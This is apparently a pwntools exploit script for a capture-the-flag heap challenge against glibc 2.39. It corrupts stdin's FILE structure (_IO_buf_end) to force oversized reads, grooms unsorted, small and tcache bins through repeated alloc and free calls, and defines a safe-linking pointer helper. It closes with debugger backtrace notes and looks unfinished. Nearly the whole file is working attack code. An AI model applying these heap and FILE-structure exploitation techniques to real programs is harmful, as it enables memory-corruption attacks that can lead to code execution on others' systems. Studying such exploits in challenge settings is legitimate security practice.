#!/usr/bin/env python3

from pwn import *

exe = context.binary = ELF(args.EXE or '', checksec=True)
# libc = exe.libc
# context.terminal = ["terminator", "-u", "-e"]
context.terminal = ["remotinator", "vsplit", "-x"]

gdbscript = '''
# tbreak main
dir ./glibc-2.39
# b *slam+260
continue
'''

pre_argv = []
post_argv = []

def get_conn(pre_argv=[], post_argv=[], gdbscript="", *a, **kw):
    host = args.HOST or ''
    port = int(args.PORT or 0)
    gdbscript = '\n'.join(line for line in gdbscript.splitlines() if line and not line.startswith('#'))
    exe_name = os.path.basename(exe.path)
    cmd = pre_argv + [exe.path] + post_argv

    if args.DOCKER:
        if args.REMOTE:
            p = remote(host, port, *a, **kw)
        else:
            p = process(f'docker run -i --rm {args.DOCKER}', shell=True)
        if args.GDB:
            sleep(1) # TODO: find better method
            gdb.attach(pidof(exe_name)[0], gdbscript=gdbscript, exe=exe.path, *a, **kw)
        return p
    if args.GDB:
        return gdb.debug(cmd, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote(host, port, *a, **kw)

    return process(cmd, *a, **kw)

io = get_conn(pre_argv, post_argv, gdbscript)
r = lambda *a, **k: io.recv(*a, **k)
rl = lambda *a, **k: io.recvline(*a, **k)
ru = lambda *a, **k: io.recvuntil(*a, **k)
cl = lambda *a, **k: io.clean(*a, **k)
s = lambda *a, **k: io.send(*a, **k)
sa = lambda *a, **k: io.sendafter(*a, **k)
sl = lambda *a, **k: io.sendline(*a, **k)
sla = lambda *a, **k: io.sendlineafter(*a, **k)
ia = lambda *a, **k: io.interactive(*a, **k)
def protect_ptr(pos, ptr): return (pos >> 12) ^ ptr

def trace(func):
    def wrapper(*args, **kwargs):
        info(f"{func.__name__} {args} {kwargs}")
        return func(*args, **kwargs)
    return wrapper


@trace
def alloc(idx, size, content=b''):
    sla(b'cmd>', b'1')
    sla(b'index>', f'{idx}'.encode())
    sla(b'size>', f'{size}'.encode())
    sl(content)



@trace
def free(idx):
    sla(b'cmd>', b'2')
    sla(b'index>', f'{idx}'.encode())


@trace
def slam(idx, pos):
    assert idx <= 0xd8 # size of stdin
    sla(b'cmd>', b'3')
    sla(b'index>', f'{idx}'.encode())
    sla(b'pos>', f'{pos}'.encode())


#     _IO_buf_end = 0x7ffff7e04644 <_IO_2_1_stdout_+132> "",
# change _IO_buf_end, so 
#  count = _IO_SYSREAD (fp, fp->_IO_buf_base,
#               fp->_IO_buf_end - fp->_IO_buf_base);
# reads more bytes
slam(65, 0)


# s(flat(
#     b'A' * 0x1000,
#     0,
#     chunk_size|1,
# ))

alloc(0, 0x3d8)
free(0)
alloc(0, 0x3e8)
free(0)

unsorted_start = alloc(0, 0x88)
alloc(3, 0x18)
unsorted_middle = alloc(1, 0x88)
alloc(3, 0x18)
unsorted_end = alloc(2, 0x88)
alloc(3, 0x18)


for _ in range(16):
    alloc(0, 0x440, b'unsorted')
    alloc(3, 0x100, b'separator2') # size has to be greater than smallbin
    free(0)
    alloc(0, 0x440-0x88, b'X' * 0x100)
    alloc(0, 0x240, b'X' * 0x100) # creates smallbin


pause()
alloc(3, 0x3000-0x100)
alloc(3, 0x3000-0x100)
alloc(3, 0x9e0-0x10)
alloc(3, 0x100, flat(
    0x10000,
    0x20
))


# move smallbins into tcache
alloc(3, 0x88, b'mov')

ia()



"""
 ► 0   0x74927171ba50 read
   1   0x749271692795 _IO_file_underflow+357
   2   0x7492716955c2 _IO_default_uflow+50
   3   0x74927166c1b4 __vfscanf_internal+2452
   4   0x74927165feb6 __isoc99_scanf+182
   5   0x61b66b4f42aa get_num+78
   6   0x61b66b4f466b menu+69
"""

"""
pwndbg> dist &main_arena stdout
0x7346f9603ac0->0x7346f96045c0 is 0xb00 bytes (0x160 words)

"""